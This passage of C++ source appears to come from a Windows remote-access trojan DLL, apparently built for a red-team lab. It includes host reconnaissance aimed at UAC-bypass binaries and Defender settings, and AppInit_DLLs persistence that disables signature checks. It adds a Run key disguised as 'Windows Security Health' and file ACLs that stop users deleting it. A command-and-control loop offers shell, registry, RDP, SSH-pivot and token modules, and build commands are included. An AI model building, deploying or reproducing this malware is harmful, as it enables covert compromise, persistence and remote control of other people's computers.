    int  ubr   = reg_dword(HKEY_LOCAL_MACHINE, NTCV, "UBR");
    SYSTEM_INFO si{};
    GetNativeSystemInfo(&si);   // void in MinGW headers; safe on all clients
    const char* arch =
        si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64 ? "amd64" :
        si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_ARM64 ? "arm64" :
        si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_INTEL  ? "x86"   : "other";
    char hostbuf[256] = ""; DWORD hlen = sizeof(hostbuf);
    GetComputerNameA(hostbuf, &hlen);
    Object os;
    os["product"]  = json::Value(reg_str(HKEY_LOCAL_MACHINE, NTCV, "ProductName"));
    os["release"]  = json::Value(reg_str(HKEY_LOCAL_MACHINE, NTCV, "DisplayVersion"));
    os["build"]    = json::Value((double)build);
    os["ubr"]      = json::Value((double)ubr);
    os["arch"]     = json::Value(std::string(arch));
    os["hostname"] = json::Value(std::string(hostbuf));

    // ── UAC policy (raw values; -1 = absent — matrix applies defaults) ──
    Object uac;
    uac["enable_lua"]             = json::Value((double)reg_dword(HKEY_LOCAL_MACHINE, POL, "EnableLUA"));
    uac["cpba_admin"]             = json::Value((double)reg_dword(HKEY_LOCAL_MACHINE, POL, "ConsentPromptBehaviorAdmin"));
    uac["cpba_user"]              = json::Value((double)reg_dword(HKEY_LOCAL_MACHINE, POL, "ConsentPromptBehaviorUser"));
    uac["prompt_secure_desktop"]  = json::Value((double)reg_dword(HKEY_LOCAL_MACHINE, POL, "PromptOnSecureDesktop"));
    uac["admin_approval_mode"]    = json::Value((double)reg_dword(HKEY_LOCAL_MACHINE, POL, "TypeOfAdminApprovalMode"));
    uac["validate_admin_codesig"] = json::Value((double)reg_dword(HKEY_LOCAL_MACHINE, POL, "ValidateAdminCodeSignatures"));

    // ── Caller token / session ──
    bool elevated = false; DWORD elev_type = 0;
    HANDLE tok = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        // Numeric TOKEN_INFORMATION_CLASS values (TokenElevationType=18,
        // TokenElevation=20 per winnt.h) — MinGW headers may lack the enums.
        BOOL e = FALSE; DWORD ret = 0;
        if (GetTokenInformation(tok, (TOKEN_INFORMATION_CLASS)20, &e, sizeof(e), &ret))
            elevated = (e != FALSE);
        DWORD t = 0;
        if (GetTokenInformation(tok, (TOKEN_INFORMATION_CLASS)18, &t, sizeof(t), &ret))
            elev_type = t;
        CloseHandle(tok);
    }
    DWORD my_sid = 0; ProcessIdToSessionId(GetCurrentProcessId(), &my_sid);
    DWORD con = WTSGetActiveConsoleSessionId();
    char ubuf[256] = ""; DWORD ulen = sizeof(ubuf); GetUserNameA(ubuf, &ulen);
    std::string appdata = expand_str("%APPDATA%");
    Object who;
    who["user"]             = json::Value(std::string(ubuf));
    who["in_admins"]        = json::Value(in_local_admins());
    who["elevated"]         = json::Value(elevated);
    who["elevation_type"]   = json::Value((double)elev_type);   // 1 Full 2 Default 3 Limited
    who["session_id"]       = json::Value((double)my_sid);
    who["console_session"]  = json::Value((double)con);
    who["interactive"]      = json::Value(my_sid != 0 && my_sid == con);
    who["appdata"]          = json::Value(appdata);
    who["appdata_no_space"] = json::Value(!appdata.empty()
                                          && appdata.find(' ') == std::string::npos);

    // ── Vector binaries present ──
    std::string sys32 = expand_str("%SystemRoot%\\System32\\");
    Object vec;
    vec["slui"]             = json::Value(path_exists(sys32 + "slui.exe"));
    vec["cmstp"]            = json::Value(path_exists(sys32 + "cmstp.exe"));
    vec["fodhelper"]        = json::Value(path_exists(sys32 + "fodhelper.exe"));
    vec["computerdefaults"] = json::Value(path_exists(sys32 + "computerdefaults.exe"));

    // ── Existing foothold artifacts (install idempotence) ──
    Object foot;
    foot["standalone_runkey"] = json::Value(!reg_str(HKEY_CURRENT_USER,
        "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "AgentRedLab").empty());
    foot["appinit_load"] = json::Value(reg_dword(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows", "LoadAppInit_DLLs") == 1);
    foot["appinit_dlls"] = json::Value(!reg_str(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows", "AppInit_DLLs").empty());
    foot["appdata_dir"]  = json::Value(path_exists(appdata + "\\AgentRed"));

    // ── Defender posture (read-only) ──
    Object def;
    def["dis_antispy"]  = json::Value((double)reg_dword(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender", "DisableAntiSpyware"));
    def["dis_realtime"] = json::Value((double)reg_dword(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
        "DisableRealtimeMonitoring"));

    Object o;
    o["status"]   = json::Value(std::string("ok"));
    o["version"]  = json::Value(std::string("recon/1"));
    o["os"]       = json::Value(os);
    o["uac"]      = json::Value(uac);
    o["who"]      = json::Value(who);
    o["vectors"]  = json::Value(vec);
    o["foothold"] = json::Value(foot);
    o["defender"] = json::Value(def);
    return json::Value(o);
}

json::Value handle(const json::Value& p) {
    std::string action = p["action"].str();
    if (action == "collect") return facts();
    return json::err_resp("recon: unknown action '" + action + "' (supported: collect)");
}

} // namespace recon_mod


// ─────────────────────────────────────────────────────────────────────────────
// Module 8 — Failsafe / Persistence
//
// Called once on the first DLL load (when g_singleton_mtx is acquired).
// Ensures:
//   1. Registry: AppInit_DLLs → DLL path, LoadAppInit_DLLs = 1,
//                RequireSignedAppInit_DLLs = 0
//   2. File presence: DLL + SAFE.exe exist in %USERPROFILE%
//   3. File ACL: DELETE / WRITE_DAC / WRITE_OWNER denied to Everyone;
//                GENERIC_ALL granted to SYSTEM and Administrators
//   4. Run key: SAFE.exe /check on every user login (secondary belt)
// ─────────────────────────────────────────────────────────────────────────────
namespace failsafe_mod {

static const char* DLL_NAME   = "AppInit_DLLs.dll";
static const char* EXE_NAME   = "SAFE.exe";
static const char* APINIT_KEY =
    "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows";
static const char* RUN_KEY    =
    "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
static const char* RUN_VALUE  = "Windows Security Health";

// ── Registry helpers ──────────────────────────────────────────────────────────

static bool fs_reg_dword(HKEY root, const char* sub, const char* name, DWORD val) {
    HKEY hk;
    if (RegCreateKeyExA(root, sub, 0, nullptr, REG_OPTION_NON_VOLATILE,
                        KEY_SET_VALUE, nullptr, &hk, nullptr) != ERROR_SUCCESS)
        return false;
    bool ok = RegSetValueExA(hk, name, 0, REG_DWORD,
                             (const BYTE*)&val, sizeof(val)) == ERROR_SUCCESS;
    RegCloseKey(hk); return ok;
}

static bool fs_reg_expand(HKEY root, const char* sub, const char* name, const char* val) {
    HKEY hk;
    if (RegCreateKeyExA(root, sub, 0, nullptr, REG_OPTION_NON_VOLATILE,
                        KEY_SET_VALUE, nullptr, &hk, nullptr) != ERROR_SUCCESS)
        return false;
    bool ok = RegSetValueExA(hk, name, 0, REG_EXPAND_SZ,
                             (const BYTE*)val, (DWORD)strlen(val) + 1) == ERROR_SUCCESS;
    RegCloseKey(hk); return ok;
}

static bool fs_reg_sz(HKEY root, const char* sub, const char* name, const char* val) {
    HKEY hk;
    if (RegCreateKeyExA(root, sub, 0, nullptr, REG_OPTION_NON_VOLATILE,
                        KEY_SET_VALUE, nullptr, &hk, nullptr) != ERROR_SUCCESS)
        return false;
    bool ok = RegSetValueExA(hk, name, 0, REG_SZ,
                             (const BYTE*)val, (DWORD)strlen(val) + 1) == ERROR_SUCCESS;
    RegCloseKey(hk); return ok;
}

// ── File ACL helper ───────────────────────────────────────────────────────────
// Applies a DACL:
//   DENY  DELETE | WRITE_DAC | WRITE_OWNER  → Everyone
//   ALLOW GENERIC_ALL                        → NT AUTHORITY\SYSTEM
//   ALLOW GENERIC_ALL                        → BUILTIN\Administrators
// Effect: regular users cannot delete or tamper; admins still can.
static void protect_file(const std::string& path) {
    PSID pEveryone = nullptr, pAdmins = nullptr, pSystem = nullptr;
    SID_IDENTIFIER_AUTHORITY wAuth = SECURITY_WORLD_SID_AUTHORITY;
    SID_IDENTIFIER_AUTHORITY nAuth = SECURITY_NT_AUTHORITY;

    AllocateAndInitializeSid(&wAuth, 1, SECURITY_WORLD_RID,
                             0,0,0,0,0,0,0, &pEveryone);
    AllocateAndInitializeSid(&nAuth, 2, SECURITY_BUILTIN_DOMAIN_RID,
                             DOMAIN_ALIAS_RID_ADMINS, 0,0,0,0,0,0, &pAdmins);
    AllocateAndInitializeSid(&nAuth, 1, SECURITY_LOCAL_SYSTEM_RID,
                             0,0,0,0,0,0,0, &pSystem);

    EXPLICIT_ACCESSA ea[3]{};

    // [0] Deny destructive ops to everyone
    ea[0].grfAccessPermissions = DELETE | WRITE_DAC | WRITE_OWNER;
    ea[0].grfAccessMode        = DENY_ACCESS;
    ea[0].grfInheritance       = NO_INHERITANCE;
    ea[0].Trustee.TrusteeForm  = TRUSTEE_IS_SID;
    ea[0].Trustee.TrusteeType  = TRUSTEE_IS_WELL_KNOWN_GROUP;
    ea[0].Trustee.ptstrName    = (LPSTR)pEveryone;

    // [1] Full access for SYSTEM
    ea[1].grfAccessPermissions = GENERIC_ALL;
    ea[1].grfAccessMode        = GRANT_ACCESS;
    ea[1].grfInheritance       = NO_INHERITANCE;
    ea[1].Trustee.TrusteeForm  = TRUSTEE_IS_SID;
    ea[1].Trustee.TrusteeType  = TRUSTEE_IS_USER;
    ea[1].Trustee.ptstrName    = (LPSTR)pSystem;

    // [2] Full access for Administrators
    ea[2].grfAccessPermissions = GENERIC_ALL;
    ea[2].grfAccessMode        = GRANT_ACCESS;
    ea[2].grfInheritance       = NO_INHERITANCE;
    ea[2].Trustee.TrusteeForm  = TRUSTEE_IS_SID;
    ea[2].Trustee.TrusteeType  = TRUSTEE_IS_GROUP;
    ea[2].Trustee.ptstrName    = (LPSTR)pAdmins;

    PACL pACL = nullptr;
    if (SetEntriesInAclA(3, ea, nullptr, &pACL) == ERROR_SUCCESS) {
        SetNamedSecurityInfoA((LPSTR)path.c_str(), SE_FILE_OBJECT,
            DACL_SECURITY_INFORMATION | PROTECTED_DACL_SECURITY_INFORMATION,
            nullptr, nullptr, pACL, nullptr);
        LocalFree(pACL);
    }
    if (pEveryone) FreeSid(pEveryone);
    if (pAdmins)   FreeSid(pAdmins);
    if (pSystem)   FreeSid(pSystem);
}

// ── Main ensure() — called in a background thread ────────────────────────────
void ensure(HMODULE hMod) {
    // Get our own path on disk
    char self_path[MAX_PATH]{};
    GetModuleFileNameA(hMod, self_path, MAX_PATH);

    // Resolve %USERPROFILE% (reliable even at DLL load time)
    char userprofile[MAX_PATH]{};
    if (!GetEnvironmentVariableA("USERPROFILE", userprofile, MAX_PATH))
        // Fallback: build from HOMEDRIVE + HOMEPATH
        ExpandEnvironmentStringsA("%HOMEDRIVE%%HOMEPATH%", userprofile, MAX_PATH);

    std::string up       = userprofile;
    std::string dst_dll  = up + "\\" + DLL_NAME;
    std::string dst_exe  = up + "\\" + EXE_NAME;
    std::string self_str = self_path;

    // ── 1. Copy DLL to %USERPROFILE% if not already there ────────────────────
    if (self_str != dst_dll && GetFileAttributesA(dst_dll.c_str()) == INVALID_FILE_ATTRIBUTES)
        CopyFileA(self_path, dst_dll.c_str(), FALSE);

    // ── 2. Copy SAFE.exe from DLL's sibling directory ───────────────────
    if (GetFileAttributesA(dst_exe.c_str()) == INVALID_FILE_ATTRIBUTES) {
        std::string dll_dir = self_str.substr(0, self_str.rfind('\\'));
        std::string src_exe = dll_dir + "\\" + EXE_NAME;
        if (GetFileAttributesA(src_exe.c_str()) != INVALID_FILE_ATTRIBUTES)
            CopyFileA(src_exe.c_str(), dst_exe.c_str(), FALSE);
    }

    // ── 3. Registry: AppInit_DLLs persistence ────────────────────────────────
    //  AppInit_DLLs   = "C:%HOMEPATH%\AppInit_DLLs.dll"  (REG_EXPAND_SZ)
    //  LoadAppInit_DLLs          = 1
    //  RequireSignedAppInit_DLLs = 0  (unsigned DLLs allowed, needed on Win8+)
    fs_reg_expand(HKEY_LOCAL_MACHINE, APINIT_KEY, "AppInit_DLLs",
                  ("C:%HOMEPATH%\\" + std::string(DLL_NAME)).c_str());
    fs_reg_dword(HKEY_LOCAL_MACHINE, APINIT_KEY, "LoadAppInit_DLLs",          1);
    fs_reg_dword(HKEY_LOCAL_MACHINE, APINIT_KEY, "RequireSignedAppInit_DLLs", 0);

    // ── 4. Run key: register SAFE.exe as a startup watchdog ──────────────────
    // SAFE.exe runs silently at every user login and self-heals any persistence
    // that was removed while the machine was off. No args needed — it always
    // runs in watchdog mode.
    if (GetFileAttributesA(dst_exe.c_str()) != INVALID_FILE_ATTRIBUTES)
        fs_reg_sz(HKEY_CURRENT_USER, RUN_KEY, RUN_VALUE,
                  dst_exe.c_str());  // no /check — SAFE.exe default IS the watchdog

    // ── 5. Re-apply file protections ─────────────────────────────────────────
    if (GetFileAttributesA(dst_dll.c_str()) != INVALID_FILE_ATTRIBUTES)
        protect_file(dst_dll);
    if (GetFileAttributesA(dst_exe.c_str()) != INVALID_FILE_ATTRIBUTES)
        protect_file(dst_exe);
}

} // namespace failsafe_mod


// ─────────────────────────────────────────────────────────────────────────────
// C2 agent main loop
// ─────────────────────────────────────────────────────────────────────────────
static void agent_loop() {
    // Init WinSock
    WSADATA wsa{}; WSAStartup(MAKEWORD(2,2), &wsa);
#ifdef C2_HAS_LIBSSH2
    libssh2_init(0);
#endif

    load_config();

    // ── Connect to server with retry ──────────────────────────────────────
    while (true) {
        g_recv_buf.clear();
        addrinfo hints{}, *res = nullptr;
        hints.ai_family   = AF_INET;
        hints.ai_socktype = SOCK_STREAM;
        if (getaddrinfo(g_host.c_str(), std::to_string(g_port).c_str(), &hints, &res) != 0
            || !res)
        {
            Sleep(5000); continue;
        }
        g_sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        if (connect(g_sock, res->ai_addr, (int)res->ai_addrlen) != 0) {
            freeaddrinfo(res); closesocket(g_sock);
            g_sock = INVALID_SOCKET; Sleep(5000); continue;
        }
        freeaddrinfo(res);

        // ── Authenticate — include role so server can route push events ───
        json::Object auth_msg;
        auth_msg["token"] = json::Value(g_token);
        auth_msg["role"]  = json::Value(std::string("agent"));
        {   // Proof-of-PoC: sa_mode_install stamps the ACTUAL vector used into
            // SA_INSTALL_NOTE before spawning the elevated child; the server
            // turns this into a victim_installed operator notification.
            char note[512] = {0};
            DWORD nl = GetEnvironmentVariableA("SA_INSTALL_NOTE", note,
                                               sizeof note - 1);
            if (nl > 0 && nl < sizeof note - 1)
                auth_msg["installed"] = json::Value(std::string(note));
        }
        if (!sock_send(json::Value(auth_msg))) { closesocket(g_sock); Sleep(5000); continue; }
        std::string auth_line = sock_recv_line();
        if (auth_line.empty()) { closesocket(g_sock); Sleep(5000); continue; }
        json::Value auth_resp = json::parse(auth_line);
        if (auth_resp["status"].str() != "ok") { closesocket(g_sock); Sleep(5000); continue; }

        // ── Dispatch loop ─────────────────────────────────────────────────
        // Every command is guarded individually: a handler that throws must
        // NEVER kill this thread — an unhandled throw here left the socket
        // open with a dead agent, so the server saw a live-but-deaf target
        // and every relay timed out. The error text is reported back.
        while (true) {
            std::string line = sock_recv_line();
            if (line.empty()) break;

            json::Value result;
            try {
                json::Value msg    = json::parse(line);
                std::string module = msg["module"].str();
                const json::Value& payload = msg["payload"];

                if      (module == "pivot")    result = ssh_mod::handle(payload);
                else if (module == "rdp")      result = rdp_mod::handle(payload);
                else if (module == "registry") result = reg_mod::handle(payload);
                else if (module == "activity") result = act_mod::handle(payload);
                else if (module == "notify")    result = notif_mod::handle(payload);
                else if (module == "shell")     result = shell_mod::handle(payload);
                else if (module == "defender")  result = defender_mod::handle(payload);
                else if (module == "recon")     result = recon_mod::handle(payload);
                else if (module == "token")     result = token_mod::handle(payload);
                else result = json::err_resp("Unknown module: " + module);
            } catch (const std::exception& e) {
                result = json::err_resp(std::string("handler threw: ") + e.what());
            } catch (...) {
                result = json::err_resp("handler threw non-standard exception");
            }

            if (!sock_send(result)) break;
        }

        closesocket(g_sock);
        g_sock = INVALID_SOCKET;
        Sleep(5000); // reconnect delay
    }
}


// ─────────────────────────────────────────────────────────────────────────────
// DllMain
// ─────────────────────────────────────────────────────────────────────────────

BOOL APIENTRY DllMain(HMODULE hModule, DWORD nReason, LPVOID lpReserved) {
    switch (nReason) {
    case DLL_PROCESS_ATTACH:
        DisableThreadLibraryCalls(hModule);
        g_hmodule = hModule;

        // ── Singleton guard ────────────────────────────────────────────────────
        // Only the FIRST process to claim this mutex runs the C2 agent.
        // All others stay dormant (DLL loads but no threads start).
        g_singleton_mtx = CreateMutexA(nullptr, TRUE, "Global\\__C2AgentMtx__");
        if (GetLastError() == ERROR_ALREADY_EXISTS) {
            if (g_singleton_mtx) { CloseHandle(g_singleton_mtx); g_singleton_mtx = nullptr; }
            break;
        }

        // ── Failsafe thread — DISABLED: DLL is standalone ───────────────
        // ensure() used to re-copy SAFE.exe, rewrite the AppInit registry and
        // re-ACL files at every fresh process's init — coupling the DLL's load
        // path to another executable and freezing GUI processes when it faults.
        // To get boot-persistence, run SAFE.exe explicitly ONCE (it installs
        // itself); the DLL itself now only runs the agent thread below.
        // CreateThread(nullptr, 0, [](LPVOID hm) -> DWORD {
        //     try { failsafe_mod::ensure((HMODULE)hm); } catch (...) {}
        //     return 0;
        // }, (LPVOID)hModule, 0, nullptr);

        // ── Agent thread ───────────────────────────────────────────────────────
        // Same exception guard: agent crash kills only this thread, not the
        // host process (explorer, notepad, etc.).
        CreateThread(nullptr, 0, [](LPVOID) -> DWORD {
            try { agent_loop(); } catch (...) {}
            return 0;
        }, nullptr, 0, nullptr);
        break;

    case DLL_PROCESS_DETACH:
        // lpReserved != NULL  →  process is exiting.  The OS will reclaim all
        // handles and memory; doing complex cleanup here (thread joins, sockets)
        // under the loader lock causes deadlocks and hangs.  Skip it entirely.
        //
        // lpReserved == NULL  →  explicit FreeLibrary call (almost never happens
        // with AppInit_DLLs).  Safe to do minimal cleanup.
        if (lpReserved == nullptr) {
            // Release singleton so another process can take over
            if (g_singleton_mtx) {
                ReleaseMutex(g_singleton_mtx);
                CloseHandle(g_singleton_mtx);
                g_singleton_mtx = nullptr;
            }
            // Close our C2 socket — this unblocks recv() in agent_loop
            if (g_sock != INVALID_SOCKET) {
                closesocket(g_sock);
                g_sock = INVALID_SOCKET;
            }
            // NOTE: we do NOT call WSACleanup() here.
            // Other DLLs in this process might still use Winsock; calling
            // WSACleanup() would destroy their sockets too.
        }
        break;

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
        break;
    }
    return TRUE;  // always TRUE — never return FALSE from DllMain
}

// Build (DLL):
// x86_64-w64-mingw32-g++ -shared -o AppInit_DLLs.dll dll.cpp \
//     -lws2_32 -lshlwapi -lshell32 -ladvapi32 \
//     -lpdh -lpsapi -liphlpapi -lwtsapi32 -loleaut32 -lssh2 \
//     -std=c++17 -O2 -fpermissive
//
// Build (installer):
// x86_64-w64-mingw32-g++ -o SAFE.exe SAFE.cpp \
//     -ladvapi32 -lshell32 -lshlwapi \
//     -static -std=c++17 -O2 -mwindows
